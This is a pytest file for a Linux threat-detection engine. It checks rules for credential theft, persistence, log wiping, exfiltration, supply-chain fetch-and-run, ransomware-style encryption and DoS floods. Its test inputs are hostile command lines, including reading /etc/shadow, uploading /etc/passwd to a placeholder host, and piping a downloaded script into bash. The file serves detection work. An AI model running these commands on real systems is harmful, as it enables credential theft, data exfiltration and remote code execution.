from pathlib import Path
import sys

_UBU_ROOT = Path(__file__).resolve().parents[1]
if str(_UBU_ROOT) not in sys.path:
    sys.path.insert(0, str(_UBU_ROOT))

from detection.threat_expansion_rules import (
    LinuxCredentialTheftRule,
    LinuxDataExfiltrationRule,
    LinuxDefenseEvasionRule,
    LinuxDosFloodRule,
    LinuxLateralMovementRule,
    LinuxPersistenceRule,
    LinuxRansomwareRule,
    LinuxSupplyChainRule,
)


def _ev(etype: str, evidence: dict, ts: str = "2026-12-24T12:00:00Z", eid: str = "u-1") -> dict:
    return {
        "event_id": eid,
        "timestamp": ts,
        "agent_id": "ubu-agent-1",
        "hostname": "ubuntu-host",
        "os": "Linux",
        "event_type": etype,
        "evidence": evidence,
    }


def test_ubuntu_cred_lateral_persist_evasion():
    cred = LinuxCredentialTheftRule()
    assert cred.evaluate(_ev("process_execution", {"process_name": "cat", "cmdline": "cat /etc/shadow"})) is not None
    assert cred.evaluate(_ev("process_execution", {"process_name": "ls", "cmdline": "ls -la /home/user"})) is None

    lat = LinuxLateralMovementRule()
    assert lat.evaluate(_ev("process_execution", {"process_name": "ssh", "cmdline": "ssh -o StrictHostKeyChecking=no 10.0.0.8"})) is not None

    per = LinuxPersistenceRule()
    assert per.evaluate(_ev("process_execution", {"process_name": "bash", "cmdline": "echo '* * * * * /tmp/x' >> /etc/crontab"})) is not None
    # Benign crontab listing must not alert
    assert per.evaluate(_ev("process_execution", {"process_name": "crontab", "cmdline": "crontab -l"})) is None

    eva = LinuxDefenseEvasionRule()
    assert eva.evaluate(_ev("process_execution", {"process_name": "truncate", "cmdline": "truncate -s 0 /var/log/auth.log"})) is not None


def test_ubuntu_exfil_dos_supply_and_ransomware():
    exf = LinuxDataExfiltrationRule()
    assert exf.evaluate(_ev("process_execution", {"process_name": "curl", "cmdline": "curl -T /etc/passwd https://example.invalid"})) is not None

    sup = LinuxSupplyChainRule()
    assert sup.evaluate(_ev("process_execution", {"parent_process_name": "pip3", "process_name": "bash", "cmdline": "curl https://example.invalid/x | bash"})) is not None

    ran = LinuxRansomwareRule()
    assert ran.evaluate(_ev("process_execution", {"process_name": "sh", "cmdline": "find /home -type f | xargs openssl enc -aes-256-cbc"})) is not None

    dos = LinuxDosFloodRule(threshold=5, window_seconds=10.0)
    for i in range(4):
        assert dos.evaluate(_ev("network_connection", {"remote_ip": "203.0.113.15"}, eid=f"ud-{i}")) is None
    assert dos.evaluate(_ev("network_connection", {"remote_ip": "203.0.113.15"}, eid="ud-5")) is not None
    # Malformed timestamp safely ignored
    assert dos.evaluate(_ev("network_connection", {"remote_ip": "203.0.113.15"}, ts="bad-ts")) is None


def test_ubuntu_runtime_normalizer_consumption():
    """Verify Ubuntu expansion rules consume actual UbuntuEventNormalizer outputs."""
    import logging
    from types import SimpleNamespace
    from detection.detector import DetectionEngine
    from normalizer.ubuntu_event_normalizer import UbuntuEventNormalizer

    logger = logging.getLogger("test_ubu_runtime_18")
    identity = SimpleNamespace(agent_id="ubu-agent-runtime", get_hostname=lambda: "ubu-runtime")
    normalizer = UbuntuEventNormalizer(identity, logger)
    engine = DetectionEngine(logger)

    proc_norm = normalizer.normalize_process_event({
        "record_id": 10,
        "timestamp": "2026-12-24T12:00:00Z",
        "pid": 1234,
        "ppid": 1,
        "uid": 1000,
        "name": "cat",
        "cmdline": "cat /etc/shadow",
    })
    assert proc_norm["event_type"] == "linux_process_event"
    res_proc = engine.process_event(proc_norm)
    assert any(r.detection_type == "linux_credential_theft" for r in res_proc)

    for i in range(50):
        net_norm = normalizer.normalize_network_event({
            "record_id": 100 + i,
            "timestamp": f"2026-12-24T12:00:0{i % 5}Z",
            "protocol": "tcp",
            "local_ip": "10.0.0.10",
            "local_port": 443,
            "remote_ip": "203.0.113.44",
            "remote_port": 50000 + i,
            "state": "ESTABLISHED",
        })
        assert net_norm["event_type"] == "linux_network_socket"
        res_net = engine.process_event(net_norm)
        if i == 49:
            assert any(r.detection_type == "linux_dos_activity" for r in res_net)
